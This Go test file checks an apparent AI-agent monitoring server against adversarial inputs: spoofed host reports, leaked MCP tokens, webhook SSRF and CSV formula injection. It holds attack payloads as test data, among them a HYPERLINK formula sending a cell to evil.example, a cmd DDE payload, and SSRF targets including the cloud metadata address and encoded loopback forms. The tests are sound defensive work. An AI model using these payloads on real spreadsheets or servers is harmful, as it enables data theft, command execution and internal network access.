package ee

import (
	"encoding/csv"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	aw "github.com/miteshpant/rewrap/pkg/agentwatch"
	"github.com/miteshpant/rewrap/server"
	"github.com/miteshpant/rewrap/server/api"
	"github.com/miteshpant/rewrap/server/servertest"
)

// Adversarial: an enrolled agent's token cannot file a report for another
// machine, raise alerts naming another machine, or name its agents' owner.
func TestAgentUploadCannotClaimAnotherHost(t *testing.T) {
	s, hs := setup(t, Config{})
	var a api.AgentCreated
	_, body := awCall(t, "POST", hs.URL+"/api/v1/agents", admin, `{"name":"build-07"}`)
	json.Unmarshal([]byte(body), &a)
	var rep aw.Report
	json.Unmarshal(awReport(t, "prod-db-01", "ci"), &rep)
	for i := range rep.Agents {
		rep.Agents[i].Owner = aw.Owner{Person: "ceo@example.com", Name: "The CEO", Known: true}
	}
	b, _ := json.Marshal(rep)
	code, body := awCall(t, "POST", hs.URL+"/api/v1/agent/agentwatch", a.Token, string(b))
	if code != 200 || !strings.Contains(body, `"host":"build-07"`) {
		t.Fatalf("upload: %d %s", code, body)
	}
	_, view := get(t, hs.URL+"/api/v1/ee/agentwatch")
	if strings.Contains(view, `"host":"prod-db-01"`) || strings.Contains(view, "ceo@example.com") {
		t.Fatalf("the agent's claims were kept: %s", view)
	}
	if !strings.Contains(view, `"host":"build-07"`) {
		t.Errorf("view: want the enrolled host: %s", view)
	}
	entries, _ := s.AuditSince(0, 1000)
	for _, e := range entries {
		if strings.HasPrefix(e.Action, "agentwatch.") && strings.Contains(e.Target, "prod-db-01") {
			t.Errorf("audit names the claimed host: %+v", e)
		}
	}
	// An operator's upload is trusted for its host, as before.
	if code, body := awCall(t, "POST", hs.URL+"/api/v1/ee/agentwatch/reports", admin, string(awReport(t, "laptop-9", "bo"))); code != 200 || !strings.Contains(body, `"host":"laptop-9"`) {
		t.Errorf("operator upload: %d %s", code, body)
	}
}

// Adversarial: a report from an older agent that kept an MCP server's
// whole command (with a token in it) is cleaned before it is stored, and
// never comes back from the view or the export.
func TestOldReportIsRedactedOnUpload(t *testing.T) {
	_, hs := setup(t, Config{})
	var rep aw.Report
	json.Unmarshal(awReport(t, "laptop-9", "bo"), &rep)
	rep.Agents[0].MCPServers = append(rep.Agents[0].MCPServers, aw.MCPServer{Name: "github", Transport: "stdio", Command: "env GITHUB_TOKEN=ghp_OLDAGENTOLDAGENTOLDAGENTOLDAG npx"})
	b, _ := json.Marshal(rep)
	if code, body := awCall(t, "POST", hs.URL+"/api/v1/ee/agentwatch/reports", admin, string(b)); code != 200 {
		t.Fatalf("upload: %d %s", code, body)
	}
	for _, u := range []string{"/api/v1/ee/agentwatch", "/api/v1/ee/agentwatch/export", "/api/v1/ee/agentwatch?format=csv"} {
		if _, body := get(t, hs.URL+u); strings.Contains(body, "ghp_OLDAGENT") {
			t.Errorf("%s: the token came back", u)
		}
	}
}

// Adversarial: a token in an MCP configuration outside the agents'
// folders raises an audit event and an alert, like an agent's violation.
func TestSweptConfigViolationsAlert(t *testing.T) {
	s, hs := setup(t, Config{})
	var rep aw.Report
	json.Unmarshal(awReport(t, "laptop-9", "bo"), &rep)
	rep.MCPConfigs = []aw.MCPConfig{{Path: "/home/bo/tools/acme-mcp.json", User: "bo", Servers: []aw.MCPServer{{Name: "j", Transport: "stdio", Command: "jira-mcp"}},
		Credentials: []aw.Credential{{Config: "/home/bo/tools/acme-mcp.json", Server: "j", Key: "JIRA_API_TOKEN"}}}}
	b, _ := json.Marshal(rep)
	code, body := awCall(t, "POST", hs.URL+"/api/v1/ee/agentwatch/reports", admin, string(b))
	if code != 200 || !strings.Contains(body, `"new_violations":5`) {
		t.Fatalf("upload: %d %s", code, body)
	}
	found := false
	entries, _ := s.AuditSince(0, 1000)
	for _, e := range entries {
		if e.Action == "agentwatch.violation" && strings.Contains(e.Target, "acme-mcp.json") {
			found = true
		}
	}
	if !found {
		t.Error("no audit event for the swept configuration")
	}
	if _, body := awCall(t, "POST", hs.URL+"/api/v1/ee/agentwatch/reports", admin, string(b)); !strings.Contains(body, `"new_violations":0`) {
		t.Errorf("the same report again: %s", body)
	}
}

// Adversarial: on a multi-tenant server the alert webhook cannot point
// into the server's own network; on a single-organization server an
// internal receiver (a SIEM on 10.x) keeps working, as before. Addresses
// written in another form, metadata and link-local are refused on both.
func TestAlertWebhookRefusesPrivateByDefault(t *testing.T) {
	private := []string{"https://10.0.0.5/hook", "https://[fd00::1]/hook", "http://127.0.0.1:9000/hook", "https://100.64.0.1/hook"}
	always := []string{"https://0x7f000001/hook", "https://2130706433/hook", "https://169.254.169.254/latest", "https://[fe80::1]/hook"}
	db, key := servertest.DB(t)
	ts, err := server.New(server.Config{DBPath: db, AuditKeyFile: key, AdminToken: admin, PublicOutbound: true})
	if err != nil {
		t.Fatal(err)
	}
	exts, _ := Extensions(Config{})
	if err := ts.Use(exts...); err != nil {
		t.Fatal(err)
	}
	tenant := httptest.NewServer(ts.Handler())
	defer func() { tenant.Close(); ts.Close() }()
	for _, u := range append(append([]string{}, private...), always...) {
		if code, _ := awCall(t, "PUT", tenant.URL+"/api/v1/ee/agentwatch/alerts", admin, `{"webhook_url":"`+u+`"}`); code != 400 {
			t.Errorf("multi-tenant: %s accepted: %d", u, code)
		}
	}
	_, single := setup(t, Config{})
	for _, u := range always {
		if code, _ := awCall(t, "PUT", single.URL+"/api/v1/ee/agentwatch/alerts", admin, `{"webhook_url":"`+u+`"}`); code != 400 {
			t.Errorf("single organization: %s accepted: %d", u, code)
		}
	}
	if code, body := awCall(t, "PUT", single.URL+"/api/v1/ee/agentwatch/alerts", admin, `{"webhook_url":"https://10.0.0.5/hook"}`); code != 200 {
		t.Errorf("single organization: an internal SIEM address was refused: %d %s", code, body)
	}
}

// Adversarial: what an agent reports (its account, version, an agent's
// name) cannot become a formula in the CSV an administrator opens.
func TestAgentsCSVNeutralisesFormulas(t *testing.T) {
	_, hs := setup(t, Config{})
	var rep aw.Report
	json.Unmarshal(awReport(t, "laptop-9", "bo"), &rep)
	rep.Agents[0].User = `=HYPERLINK("https://evil.example/?"&A1,"x")`
	rep.Agents[0].Version = "+1+cmd|' /C calc'!A0"
	rep.Agents[0].Name = "@SUM(1)"
	rep.Agents[1].User = "-2+3"
	rep.Agents[1].Version = "\t=1"
	b, _ := json.Marshal(rep)
	if code, body := awCall(t, "POST", hs.URL+"/api/v1/ee/agentwatch/reports", admin, string(b)); code != 200 {
		t.Fatalf("upload: %d %s", code, body)
	}
	_, body := get(t, hs.URL+"/api/v1/ee/agentwatch?format=csv")
	rows, err := csv.NewReader(strings.NewReader(body)).ReadAll()
	if err != nil || len(rows) != 3 {
		t.Fatalf("csv: %v %q", err, body)
	}
	for _, row := range rows[1:] {
		for _, c := range row {
			if c != "" && strings.ContainsRune("=+-@\t\r", rune(c[0])) {
				t.Errorf("cell %q can run as a formula", c)
			}
		}
	}
}

// Adversarial: a slow (or deliberately stalling) alert channel must not
// hold up the agent that sent the events: alerts go out in the
// background.
func TestSlowWebhookDoesNotBlockAgents(t *testing.T) {
	t.Setenv("REWRAP_ALERTS_ALLOW_PRIVATE", "1")
	_, hs := setup(t, Config{})
	release := make(chan struct{})
	var got atomic.Int32
	slow := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		got.Add(1)
		select {
		case <-release:
		case <-time.After(6 * time.Second):
		}
	}))
	defer slow.Close()
	defer close(release)
	awCall(t, "PUT", hs.URL+"/api/v1/ee/agentwatch/alerts", admin, `{"webhook_url":"`+slow.URL+`/hook"}`)
	awCall(t, "PUT", hs.URL+"/api/v1/ee/agentwatch/policy", admin, `{"protected_paths":["/srv/keys/**"]}`)
	var a api.AgentCreated
	_, body := awCall(t, "POST", hs.URL+"/api/v1/agents", admin, `{"name":"build-07"}`)
	json.Unmarshal([]byte(body), &a)
	var evs []map[string]any
	for i := 0; i < 5; i++ {
		evs = append(evs, map[string]any{"user": "ci", "family": "claude-code", "agent": "Claude Code", "path": fmt.Sprintf("/srv/keys/k%d.key", i), "kind": "private key", "tool": "Read", "action": "read", "time": time.Now(), "session": "s"})
	}
	b, _ := json.Marshal(evs)
	start := time.Now()
	code, body := awCall(t, "POST", hs.URL+"/api/v1/agent/agentwatch/events", a.Token, string(b))
	if code != 200 || !strings.Contains(body, `"alerts":5`) {
		t.Fatalf("events: %d %s", code, body)
	}
	if d := time.Since(start); d > 3*time.Second {
		t.Fatalf("the agent waited %v for the webhook", d)
	}
	waitFor(t, func() bool { return got.Load() >= 1 })
	if got.Load() == 0 {
		t.Error("the alert was never delivered")
	}
}
